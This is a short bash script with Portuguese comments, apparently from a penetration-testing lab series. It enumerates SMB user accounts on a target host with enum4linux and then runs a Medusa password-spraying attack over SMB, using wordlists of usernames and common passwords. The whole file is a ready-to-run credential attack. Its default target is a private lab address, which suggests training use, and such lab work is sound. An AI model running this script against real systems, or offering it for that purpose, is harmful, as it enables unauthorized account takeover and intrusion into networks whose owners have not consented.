#!/bin/bash
# Enumeração de usuários via SMB + password spraying com Medusa
# Uso: ./04_smb_password_spray.sh <IP_DO_ALVO>

ALVO="${1:-192.168.100.10}"
DIR="$(dirname "$0")/../wordlists"

echo "[*] Enumerando usuários SMB em $ALVO ..."
enum4linux -U "$ALVO" | tee "enum4linux_$ALVO.txt"

echo "[*] Iniciando password spraying (SMB) em $ALVO ..."
medusa -h "$ALVO" \
       -U "$DIR/usuarios_smb.txt" \
       -P "$DIR/senhas_comuns.txt" \
       -M smbnt \
       -t 4
